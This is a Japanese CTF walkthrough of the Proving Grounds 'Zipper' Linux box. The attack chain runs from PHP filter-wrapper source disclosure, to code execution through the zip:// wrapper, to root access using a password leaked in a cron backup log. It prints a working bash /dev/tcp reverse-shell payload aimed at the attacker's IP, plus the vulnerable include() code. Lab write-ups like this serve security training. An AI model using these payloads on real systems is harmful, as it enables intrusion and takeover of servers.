+++
title = "Proving Grounds Practice - Zipper Writeup"
date = "2026-11-29"
description = "PHP ZIP Wrapperを利用したRCEと、root cronのバックアップ処理から取得したパスワードによるPrivilege Escalation"
tags = ["Proving Grounds Practice", "CTF", "[Linux]", "[Zipper]", "[PHP]", "[ZIP Wrapper]", "[RCE]", "[Cron]", "[Privilege Escalation]"]
categories = ["Proving Grounds Practice"]
toc = true
draft = false
+++

## Machine Info

| Field | Details |
|-------|---------|
| Machine | Zipper |
| OS | Linux (Ubuntu) |
| Target IP | 192.168.186.229 |

---

## Reconnaissance

### Nmap Scan

まず、対象ホストに対して全TCPポートのスキャンとサービス検出、デフォルトスクリプトを実行する。

```bash
nmap -sV -sC -p- 192.168.186.229
```

スキャン結果から、以下のポートが開いていることを確認した。

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.41
```

ポート22ではOpenSSH、ポート80ではApache HTTP Serverが稼働している。

HTTPサービスにアクセスすると、`Zipper`というZIPファイル作成アプリケーションが表示された。

### Gobuster Directory Enumeration

Gobusterを使用して、公開されているディレクトリを列挙する。

```bash
gobuster dir -u http://192.168.186.229 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

確認できたパスは以下のとおり。

```text
uploads              (Status: 301)
style                (Status: 200)
server-status        (Status: 403)
```

`uploads`ディレクトリが確認できたため、ファイルアップロード機能と関連する処理を調査する。

---

## Enumeration

### PHP Source Code Disclosure

トップページのURLには、`file`パラメータが使用されていた。

```text
http://192.168.186.229/index.php?file=home
```

このパラメータに対してPHP Filter Wrapperを利用し、`index.php`のソースコードをBase64形式で取得する。

```text
http://192.168.186.229/index.php?file=php://filter/convert.base64-encode/resource=index
```

取得したBase64をデコードすると、以下のコードが確認できた。

```php
<?php
$file = $_GET['file'];
if(isset($file))
{
    include("$file".".php");
}
else
{
    include("home.php");
}
?>
```

`file`パラメータの値がそのまま`include()`に渡され、末尾に`.php`が追加される実装になっている。

同様に、`home.php`と`upload.php`のソースコードも取得した。

```text
http://192.168.186.229/index.php?file=php://filter/convert.base64-encode/resource=home
```

```text
http://192.168.186.229/index.php?file=php://filter/convert.base64-encode/resource=upload
```

### Upload Function Analysis

`upload.php`のソースコードから、アップロードされたファイルをZIPアーカイブに格納する処理が確認できた。

```php
$zip = new ZipArchive();
$zip_name = getcwd() . "/uploads/upload_" . time() . ".zip";

if ($zip->open($zip_name, ZipArchive::CREATE) !== TRUE) {
    $error .= "Sorry ZIP creation is not working currently.<br/>";
}

$imageCount = count($_FILES['img']['name']);

for($i=0;$i<$imageCount;$i++) {

    if ($_FILES['img']['tmp_name'][$i] == '') {
        continue;
    }

    $newname = date('YmdHis', time()) . mt_rand() . '.tmp';

    $zip->addFromString(
        $_FILES['img']['name'][$i],
        file_get_contents($_FILES['img']['tmp_name'][$i])
    );

    move_uploaded_file(
        $_FILES['img']['tmp_name'][$i],
        './uploads/' . $newname
    );
}

$zip->close();
```

アップロードされたファイルは、元のファイル名でZIPアーカイブに追加される。また、生成されたZIPファイルは`uploads`ディレクトリに保存される。

`index.php`の`include()`処理とPHP ZIP Wrapperを組み合わせることで、ZIP内に格納したPHPファイルを読み込ませられる可能性がある。

---

## Exploitation

### PHP ZIP Wrapper RCE

まず、リバースシェル用のPHPファイルを作成する。

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.183/445 0>&1'");?>
```

作成したPHPファイルをWebアプリケーションからアップロードする。

アップロード後、生成されたZIPファイルのURLを確認した。

```text
http://192.168.186.229/uploads/upload_1795945379.zip
```

次に、PHP ZIP Wrapperを利用して、ZIPアーカイブ内の`rev.php`を読み込ませる。

```text
http://192.168.186.229/index.php?file=zip://uploads/upload_1795945379.zip%23rev
```

`index.php`では`file`の末尾に`.php`が追加されるため、`rev`を指定することでZIP内の`rev.php`を対象にできる。

Kali側でリスナーを起動する。

```bash
nc -lvnp 445
```

URLにアクセスすると、リバースシェルを取得できた。

```text
connect to [192.168.45.183] from (UNKNOWN) [192.168.186.229] 43366
bash: cannot set terminal process group (962): Inappropriate ioctl for device
bash: no job control in this shell
www-data@zipper:/var/www/html$
```

これにより、`www-data`として初期アクセスに成功した。

### Retrieve local.txt

`/var/www`ディレクトリで`local.txt`を確認する。

```bash
cd /var/www
cat local.txt
```

---

## Privilege Escalation

### Cron Job Enumeration

LinPEASをターゲットに転送して実行し、権限昇格につながる設定を調査する。

```bash
wget http://192.168.45.183:8000/linpeas.sh
```

cron設定から、以下の処理がroot権限で毎分実行されていることを確認した。

```text
* *     * * *   root    bash /opt/backup.sh
```

対象のスクリプトの権限を確認する。

```bash
ls -lah /opt/backup.sh
```

```text
-rwxr-xr-x 1 root root 153 Aug 12  2021 /opt/backup.sh
```

### Analyze backup.sh

`/opt/backup.sh`の内容を確認する。

```bash
cat /opt/backup.sh
```

```bash
#!/bin/bash
password=`cat /root/secret`
cd /var/www/html/uploads
rm *.tmp
7za a /opt/backups/backup.zip -p$password -tzip *.zip > /opt/backups/backup.log
```

このスクリプトでは、`/root/secret`からパスワードを読み込み、7-ZipでZIPファイルをパスワード付きでバックアップしている。

バックアップ処理の実行結果は`/opt/backups/backup.log`に出力されるため、ログを確認する。

```bash
cat /opt/backups/backup.log
```

ログ内に以下の文字列が確認できた。

```text
WildCardsGoingWild
```

この文字列をrootのパスワードとして利用する。

### SSH Login as root

取得したパスワードを使い、SSHでrootログインを試みる。

```bash
ssh root@192.168.186.229
```

パスワードに`WildCardsGoingWild`を入力すると、rootでログインできた。

```bash
root@zipper:~# whoami
root
```

これにより、root権限の取得に成功した。

---

## Summary

今回の攻略では、PHP Filter Wrapperでソースコードを取得し、PHP ZIP Wrapperを利用してZIPアーカイブ内のPHPファイルを実行することで初期アクセスを取得した。

その後、root権限で毎分実行される`/opt/backup.sh`を発見し、バックアップログに出力されていた文字列をrootのパスワードとして利用することで、SSH経由でrootログインに成功した。

攻略の流れは以下のとおり。

1. NmapでSSHとHTTPを発見
2. Gobusterで`/uploads`を発見
3. PHP Filter WrapperでPHPソースコードを取得
4. `upload.php`のZIP作成処理を確認
5. PHP ZIP WrapperでZIP内のPHPファイルを実行
6. リバースシェルで`www-data`を取得
7. root cronで実行される`/opt/backup.sh`を発見
8. `/opt/backups/backup.log`から`WildCardsGoingWild`を取得
9. SSHでrootログインに成功

